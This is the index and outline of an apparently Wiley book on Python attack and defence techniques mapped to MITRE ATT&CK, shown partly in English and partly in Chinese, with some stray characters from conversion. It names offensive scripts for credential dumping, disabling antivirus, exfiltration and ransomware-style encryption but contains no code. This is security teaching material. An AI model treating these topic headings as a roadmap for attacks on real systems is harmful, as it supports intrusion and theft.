Domain Name System (DNS), 10–17

DetectAlternativeProtocol.py file, 189–190

Download Code tab, 2

duplicates, detecting, 85

DetectAntivirusService.py file, 91–92

DetectBruteForce.py file, 28–29

editPathValue function, 67

DetectDecoyCookie.py file, 152

Email Collection technique, 162–166

DetectEncryptedTraffic.py file, 174–175

embedded data, detecting, 190–191

DetectLocalStateAccess.py file, 112–113

EmptyClipboard function, 159

DetectLogonScript.py file, 80–81

enabling

audit events, 71–73

DetectNonApplicationProtocol.py file, 195–196

file auditing, 110–111

DetectPasswordChange.py file, 208–209

full access to admin shares, 143–144

encoded data, identifying, 181

DetectPathModification function, 75

encoding algorithms, 190

detectPathModification function, 75

encrypt function, 172

DetectPathModificationEvent.py file, 74–75

encrypted channel client, 171–172

DetectPathModificationRegistry.py file, 69–70

encrypted channel server, 172–173

DetectRegistryAutorun.py file, 62–63

Encrypted Channel technique, 170–176

DetectSMB.py file, 145–146

EncryptedChannelClient.py file, 171

encryption

directories, walking with Python, 99–100

data for impact, 200–202

detecting encrypted traffic, 175–176

dirnames, 99

files, 202

dirpath, 99

entropy, 175, 190, 204–205

disabling antivirus,/go, 90–93

event codes, 26

Discovery tactic

event monitoring, for defenders with WMI, 42–47

about, 125–126, 138–139

Account Discovery technique, 126–133

EvtNext function, 45

File and Directory Discovery technique, 133–138

EvtQuery function, 45

EvtRender function, 45

executeRemoteScript function, 144

Execution tactic

about, 39–40, 53

folders, 133–134, 136–138. See also files

ftplib library, 121

Scheduled Task/Job, 47–53

suggested exercises, 53

GetClipboardData function, 159

Windows Management Instrumentation (WMI), 40–47

GetClipboardOwner function, 161–162

Exfiltration tactic

GetDriveType function, 36

about, 183–184, 197

gethostbyaddr function, 12–13

Alternative Protocols technique, 184–191

Get-Item utility, 100–101

GetLogicalDriveStrings function, 35–36

Non-Application Layer Protocols technique, 191–197

getpwall function, 207

suggested exercises, 197

getTimestamps function, 138

expect function, 23

GetWindowThreadProcessID function, 162

ExtractSMTP function, 118

glob library, 165

ExtractTelnet function, 120

Google Chrome. See Chrome (Google)

field data, extracting, 181

File and Directory Discovery technique, 133–138

Hide Artifacts technique, 95–102

hiding files in alternate data streams

File Transfer Protocol (FTP), sniffing
```


 
 
## H

- `Hijack Execution Flow technique`
  - `filenames`, 99
  - `files`
    - archive, searching, 165
    - calculating entr[opies, 204–205
    - decrypting, 202
    - detecting encryption, 203–205
    - encrypting, 202
    - finding, 204
    - hiding in alternate data streams, 96–98
    - honeypot, 136–138
    - identifying to encrypt, 201–202
    - identifying valuable, 133–134
    - monitoring operations, 146–147
    - parsing differ[ent formats, 135–136
    - transferring via admin shar[es, 144
  - `HKU hive`, sear[ching, 64
  - `honeypot files and folders`, creating, 136–138
  - `HoneyResolver.py` file, 14–15
  - `HoneyScan.py` file, 6–7
  - `host`, 150
  - `HostSearch` function, 12
  - `HTTP(S)` pr[otocol, 177
  - `hwnd`, 161

## I

- `icon` = `icon`, 33
- `Impact tactic`
  - about, 199–200, 211
  - Account Access Removal technique, 205–211
  - Data Encrypted for Impact technique, 200–205
  - suggested exer[cises, 212
- `Impair Defenses technique`, 90–95
- `imports`, identifying, 85
- `Initial Access tactic`
  - about, 19–20, 37
  - Replication Through Removable Media technique, 31–36
  - suggested exer[cises, 37
  - Valid Accounts technique, 20–31
- `initialization vector (IV)`, 109
- `injecting malicious Python libraries`, 82–83
- `invoke-wmimethod` `win32_process`, 41
- `IP addr[esses`, 8

## K

- `key`, 60, 61, 68

## L

- `LastLogin.py` file, 130
- `Lateral Movement tactic`
  - about, 141–142, 154
  - Remote Services technique, 142–148
  - suggested exer[cises, 155
  - Use Alternative Authentication Material technique, 148–154
- `libraries`. See specific libraries
- `Linux passwor[ds`, 207, 210–211
- `LocalEmailFiles.py` file, 163
- `log- level` = `ERROR`, 33
- `logon scripts`, 79–81
- `LogonScript.py` file, 78–79
- `logtype`, 28
- `lparam`, 161

## M

- `MAC addr[esses`, 8
- `main` function, 12
- `malicious logon scripts`, creating, 78–80
- `malicious Python libraries`, injecting, 82–83
- `malicious tasks`, scheduling, 47–50
- `malicious.py` file, 33
- `Microsoft Of[fice files`, 135
- `MITRE ATT&CK framework`
  - about, 1–2
  - Collection tactic, 157–167
  - Command and Control tactic, 169–182
  - Credential Access tactic, 105–123
  - Defense Evasion tactic, 89–102
  - Discovery tactic, 125–139
  - Execution tactic, 39–53
  - Exfiltration tactic, 183–197
  - Impact tactic, 199–212
  - Initial Access tactic, 19–37
  - Lateral Movement tactic, 141–155
  - Persistence tactic, 55–76
  - Privilege Escalation tactic, 77–87
- `MITRE Pre- ATT&CK framework`
  - about, 1, 17
  - suggested exer[cises, 17–18
  - techniques for Reconnaissance, 2
- `mode of operation`, 109
- `ModifyClipboard.py` file, 158–159
- `MonitorClipboard.py` file, 160
- `MonitorDecoyContent.py` file, 136–137
- `msg`, 161

## N

- `name`, 150
- `name` create, 41
- `name` = `exename`, 33
- `namelist` function, 165
- `net use` command, 144
- `network connections`, creating deceptive, 120–123
- `Network Snif[fing technique`, 114–123
- `NetworkCredentialSniffing.py` file, 114–115
- `network scanning`, 2–9
- `New Technology File System (NTFS)`, 96
- `Non- Application Layer Protocols technique`, 191–197
- `NonApplicationClient.py` file, 193
- `NonApplicationServer.py` file, 193
- `NTLM Secure Service Provider (NTLMSSP)` structur[e, 148

## O

- `of[fensive DNS exploration`, 10–13
- `Of[fline Outlook Data File (OST)`, 162
- `onefile`, 33
- `open()` function, 22
- `OpenClipboard` function, 159
- `OpenEventLog()` function, 28
- `OpenKey` function, 60–61, 67, 79

## P

- `passwor[ds`, 116–117
- `ports`, 8
- `PortScan.py` file, 3
- `powershell`, 41
- `PowerShell`
  - detecting ADS with, 100–101
  - launching pr[ocesses with, 41–42
  - parsing output, 101–102
- `print` command, 194
- `Privilege Escalation tactic`
  - about, 77–78, 86
  - Boor or Logon Initialization Scripts technique, 78–81
  - Hijack Execution Flow technique, 65–69



 
 `os.path.isfile` 函数, 36

81–86

`os.system()` 函数, 34, 98

建议练习, 87

`os.walk` 函数, 99–100

## 进程

Outlook 数据文件 (PST), 162

使用 WMI 创建, 41

输出, 解析, 109

使用 PowerShell 启动, 41–42

终止, 93

## **P**

`process_iter()` 函数, 36

pandas 库, 175

`processPayloads` 函数, 175–176

### 解析

属性对话框, 111

不同文件格式, 135–136

协议隧道客户端, 177

输出, 109

协议隧道服务器, 177–179

PowerShell 输出, 101–102

协议隧道技术, 176–181

### 密码

`ProtocolDecoder.py` 文件, 179–180

访问 Windows 策略,

`ProtocolTunnelingClient.py` 文件,

128–129

177

解密, 109

`ProtocolTunnelingServer.py` 文件,

FTP, 116–117

178

Linux, 207, 210–211

`psutil` 包, 36

监控 Chrome, 110–114

`pwd` 命令, 144–145

SMTP, 117–119

`pyinstaller` 包, 32–33

使用 scapy 嗅探, 114–121

### Python

Windows, 207, 209–210

在 Python 中访问 Windows 事件日志, 28

- 路径, 100

在 Python 中访问 WMI 事件日志, 45

`Path`, 45

ADS, 97–98

### 持久化战术

将脚本转换为 Windows

关于, 55–56, 76

可执行文件, 32–33

启动或登录自动启动执行

创建库, 83

技术, 56–62

检测可疑库, 83–86 pillai86

劫持执行流技术,

如何查找库, 82–83

65–69

使用 Python 修改自动运行键, 60–61

建议练习, 76

在 Python 中执行 Telnet 查询, 23

个人可识别信息

在 Python 中启动 SSH 连接, 22

(PII), 135

使用 Python 遍历目录, 99–100

基于端口的协议识别, 116

`PythonLibraryMismatch.py` 文件, 84

**索引**

■ **Q–T 219**

## **Q**

计划任务/作业技术, 47–53

`Query`, 45

`ScheduleTracker.py` 文件, 50–51

`QueryEventLog` 函数, 28, 75, 209

计划任务, 47–53

`QueryInfoKey` 函数, 63, 64, 70, 81,

`scipy` 库, 175

92

搜索开放技术数据库

查询, 5, 51, 63, 108–109

技术, 9–17

`searchArchiveFile` 函数, 165

## **R**

密钥, 109

勒索软件, 200

安全外壳 (SSH), 22](#index_split_000.html_p44)

`rclass`, 16

`select ProcessId`, 41

`rdata`, 16

服务器消息块 (SMB), 40, 145

`ReadEventLog()` 函数, 28

### 服务器

`read_unit()` 函数, 23

关于, 28

`read_until` 函数, 121

替代协议, 186–188

侦察与资源

加密通道, 172–173

开发战术

非应用层, 193–194

关于, 1–2

协议隧道, 177–179

主动扫描技术, 2–9

`Session`, 45

搜索开放技术数据库

`SetClipboardText` 函数, 159

技术, 9–17

`SetValueEx` 函数, 61, 68, 79

相关技术, 2

`signal` 库, 93, 95

记录, DNS, 11–12

信号, 捕获, 95

递归, 5

SMTP, 提取密码,

`RegAutorun.py` 文件, 57

117–119

正则表达式, 用于数据

`sniff` 函数, 7–8

发现, 135

### 嗅探

远程过程调用 (RPC), 40

FTP 密码, 116–117

远程服务技术, 142–148

使用 scapy 嗅探密码, 114–121

`RemoteServices.py` 文件, 142–143

源端口, 4

可移动驱动器, 识别, 35–36

`split()` 函数, 22, 51

移除用户账户访问权限,

`sqlite3` 库, 109

205–208

`SSHLogin` 函数, 22

替换剪贴板数据, 159

- 流, 100

通过可移动

`StringInserts` 值, 30

介质复制技术, 31–36

`strip()` 函数, 22

`reply` 函数, 16

`stripSuffix` 函数, 15

`requests` 库, 177

`sub_key`, 60

`reserved`, 61, 68

SYN 扫描, 3–5

`resolve` 函数, 12, 15

`SYNScan` 函数, 4, 5–6, 7

反向 DNS 查找, 12–13

`sys.modules.keys()` 函数, 85

`ReverseDNS` 函数, 12–13

`rname`, 16

## **T**

`root.findall()` 方法, 46

`TaskScheduler.py` 文件, 47–48

`rtype`, 16

TCP 标志, 4, 8–9

Telnet, 23, 119–120

## **S**

`TelnetLogin` 函数, 23

扫描网络, 2–9

`TerminateAntivirus.py` 文件, 93

`scapy`, 2–6, 114–121


 
终止进程，93

220 索引

■ T–X

`TestDefaultCredentials.py` 文件，`win32api` 包，35–36

20–21

`win32evtlog` 库，28、45、85、132

文本文件，135

`win32evtlog.py`，83

`timedelta` 函数，49

`win32file` 包，35–36

时间戳，通过时间戳检测路径修改，69–71

`Win32_group` 函数，128

Windows

流量，使用 scapy 监控，7–8

访问密码策略，128–129

通过管理共享传输文件，144

ttl，16

更改密码，207

type，61、68

将可执行文件 Python 脚本转换为，32–33

## U

检测密码更改，209–210

UDP 端口号，5

未授权访问，识别默认账户的未授权访问，30

登录类型，27

URL 编码，190

为防御者监控注册表，62–65

使用替代认证材料技术，148–154

查询注册表项，63

用户访问控制（UAC），143

用户账户。*另见* 管理员账户

Windows 数据保护 API（DPAPI），108

Windows 事件日志，25–28、43–44

关于，130–133

收集数据，126–130

为防御者监控，24–41

移除访问权限，205–208

## V

访问 Piton，45

有效账户技术，20–31

为防御者进行事件监控，42–47

`ValidAccountDetection.py` 文件，24–25

使用事件日志执行代码，40–42

Windows 路径，65–71

`winreg` 库，60、67

value，61、68、150

擦除工具，200

`value_name`，61、68

`WMIDetection.py` 文件，42–43

`WMIExecution.py` 文件，40–41

## W

`wparam`，161

使用 Python 遍历目录，99–100

`Write-Host`，42

网页浏览器，从网页浏览器转储凭据，106–110

## X

网页会话 Cookie，149–154

XML 数据，在事件日志中处理 XML 数据，45–46

`WebSessionCookieHijack.py` 文件，149

`xml.etree.ElementTree.fromstring` 函数，45–46

WILEY 最终用户许可协议

访问 www.wiley.com/go/eula 以获取 Wiley 电子书 EULA。

# 文档大纲

* 封面
* 书名页
* 版权页
* 关于作者
* 致谢
* 关于技术编辑
* 内容概览
* 目录
* 引言
    * 本书的组织结构
        * 战术与技术
        * 为什么选择 MITRE ATT&CK？
    * 您需要的工具
        * 设置 Python
        * 访问代码示例
        * 安装包
    * 从这里开始
* 第 1 章 实现 Pre-ATT&CK 目标
    * 主动扫描
        * 使用 scapy 扫描网络
            * 在 scapy 中实现 SYN 扫描
            * 在 scapy 中执行 DNS 扫描
            * 运行代码
        * 面向防御者的网络扫描
            * 使用 scapy 监控流量
            * 构建欺骗性响应
            * 运行代码
    * 搜索公开技术数据库
        * 攻击性 DNS 探测
            * 搜索 DNS 记录
            * 执行 DNS 查询
            * 反向 DNS 查询
            * 运行代码
        * 面向防御者的 DNS 探测
            * 处理 DNS 请求
            * 构建 DNS 响应
            * 运行代码
    * 小结
    * 建议练习
* 第 2 章 获取初始访问权限
    * 有效账户
        * 发现默认账户
            * 访问默认凭据列表
            * 在 Python 中启动 SSH 连接
            * 在 Python 中执行 Telnet 查询
            * 运行代码
        * 面向防御者的账户监控
            * Windows 事件日志简介
            * 在 Python 中访问事件日志
            * 检测失败的登录尝试
            * 识别对默认账户的未授权访问
            * 运行代码
    * 通过可移动介质复制
        * 利用自动运行
            * 将 Python 脚本转换为 Windows 可执行文件
            * 生成自动运行文件
            * 设置可移动介质
            * 运行代码
        * 检测自动运行脚本
            * 识别可移动驱动器
            * 查找自动运行脚本


 
 - 检测自动运行进程
- 运行代码

- 小结
- 建议练习

## 第 3 章 实现代码执行

### Windows 管理规范（WMI）

### 使用 WMI 执行代码

- 使用 WMI 创建进程
- 使用 PowerShell 启动进程
- 运行代码

#### 防御者的 WMI 事件监控

- Windows 事件日志中的 WMI
- 在 Python 中访问 WMI 事件日志
- 处理事件日志 XML 数据
- 运行代码

## 计划任务/作业

#### 调度恶意任务

- 检查计划任务
- 调度恶意任务
- 运行代码

### 防御者的任务调度

- 查询计划任务
- 识别可疑任务
- 运行代码

- 小结
- 建议练习

## 第 4 章 维持持久化

### 引导或登录自动启动执行

### 利用注册表自动运行

- Windows 注册表与自动运行键
- 使用 Python 修改自动运行键
- 运行代码

### 防御者的注册表监控

- 查询 Windows 注册表键
- 搜索 HKU 配置单元
- 运行代码

## 劫持执行流程

#### 修改 Windows 路径

- 访问 Windows 路径
- 修改路径
- 运行代码

#### 防御者的路径管理

- 通过时间戳检测路径修改
- 启用审计事件
- 监控审计日志
- 运行代码

- 小结
- 建议练习

## 第 5 章 执行权限提升

## 引导或登录初始化脚本

### 创建恶意登录脚本

- 使用登录脚本实现权限提升
- 创建登录脚本
- 运行代码

### 搜索登录脚本

- 识别自动运行键
- 运行代码

## 劫持执行流程

### 注入恶意 Python 库

- Python 如何查找库
- 创建 Python 库
- 运行代码

### 检测可疑的 Python 库

- 识别导入
- 检测重复项
- 运行代码

- 小结
- 建议练习

## 第 6 章 规避防御

## 削弱防御

#### 禁用杀毒软件

- 禁用杀毒软件自动运行
- 终止进程

#### 创建诱饵杀毒软件进程

- 捕获信号
- 运行代码

### 隐藏痕迹

### 在备用数据流中隐藏文件

- 探索备用数据流
- Python 中的备用数据流
- 运行代码

### 检测备用数据流

- 使用 Python 遍历目录
- 使用 PowerShell 检测 ADS
- 解析 PowerShell 输出
- 运行代码

- 小结
- 建议练习

## 第 7 章 获取凭据

### 来自密码存储的凭据

#### 从 Web 浏览器转储凭据

- 访问 Chrome 主密钥
- 查询 Chrome 登录数据数据库
- 解析输出并解密密码
- 运行代码

### 监控 Chrome 密码

- 启用文件审计
- 检测 Local State 访问尝试
- 运行代码

## 网络嗅探

#### 使用 `scapy` 嗅探密码

- 基于端口的协议识别
- 嗅探 FTP 密码
- 提取 SMTP 密码
- 跟踪 Telnet 认证状态
- 运行代码

### 创建欺骗性网络连接

- 创建诱饵连接
- 运行代码

- 小结
- 建议练习

## 第 8 章 执行发现

## 账户发现

### 收集用户账户数据

- 识别管理员账户


 
 - 收集用户账户信息
- 访问 Windows 密码策略
- 运行代码

- 监控用户账户
  - 监控最后登录时间
  - 监控管理员登录尝试
  - 运行代码

- 文件和目录发现
  - 识别有价值的文件和文件夹
    - 用于数据发现的正则表达式
    - 解析不同文件格式
    - 运行代码
  - 创建蜜罐文件和文件夹
    - 监控诱饵内容
    - 创建诱饵内容
    - 运行代码

- 小结
- 建议练习

## 第 9 章 横向移动

- 远程服务
  - 利用 Windows 管理共享
    - 启用对管理共享的完全访问
    - 通过管理共享传输文件
    - 在管理共享上执行命令
    - 运行代码
  - 防御者的管理共享管理
    - 监控文件操作
    - 检测认证尝试
    - 运行代码

- 使用替代认证材料
  - 收集 Web 会话 Cookie
    - 访问 Web 会话 Cookie
    - 运行代码
  - 创建欺骗性 Web 会话 Cookie
    - 创建诱饵 Cookie
    - 监控诱饵 Cookie 的使用
    - 运行代码

- 小结
- 建议练习

## 第 10 章 收集情报

- 剪贴板数据
  - 从剪贴板收集数据
    - 访问 Windows 剪贴板
    - 替换剪贴板数据
  - 防御者的剪贴板管理
    - 监控剪贴板
    - 处理剪贴板消息
    - 识别剪贴板所有者
    - 运行代码

- 邮件收集
  - 收集本地邮件数据
    - 访问本地邮件缓存
    - 运行代码
  - 防范邮件收集
    - 识别邮件缓存
    - 搜索归档文件
    - 运行代码

- 小结
- 建议练习

## 第 11 章 实施命令与控制

- 加密通道
  - 通过加密通道进行命令与控制
    - 加密通道客户端
    - 加密通道服务端
    - 运行代码
  - 检测加密 C2 通道
    - 执行熵计算
    - 检测加密流量
    - 运行代码

- 协议隧道
  - 通过协议隧道进行命令与控制
    - 协议隧道客户端
    - 协议隧道服务端
    - 运行代码
  - 检测协议隧道
    - 提取字段数据
    - 识别编码数据
    - 运行代码

- 小结
- 建议练习

## 第 12 章 数据渗出

- 替代协议
  - 通过替代协议进行数据渗出
    - 替代协议客户端
    - 替代协议服务端
    - 运行代码
  - 检测替代协议
    - 检测嵌入数据
    - 运行代码

- 非应用层协议
  - 通过非应用层协议进行数据渗出
    - 非应用层客户端
    - 非应用层服务端
    - 运行代码
  - 检测非应用层渗出
    - 识别异常类型和代码值
    - 运行代码

- 小结
- 建议练习

## 第 13 章 实现影响

- 为影响而加密数据
  - 为影响而加密数据
    - 识别要加密的文件
    - 加密和解密文件
    - 运行代码
  - 检测文件加密
    - 查找感兴趣的文件
    - 计算文件熵值
    - 运行代码

- 移除账户访问权限
  - 移除用户账户的访问权限
    - 更改 Windows 密码


 
 ```
* 更改 Linux 密码
* 运行代码
    * 检测账户访问权限移除
        * 在 Windows 中检测密码更改
        * 在 Linux 中检测密码更改
        * 运行代码
* 小结
* 推荐练习
* 索引
* 最终用户许可协议
```
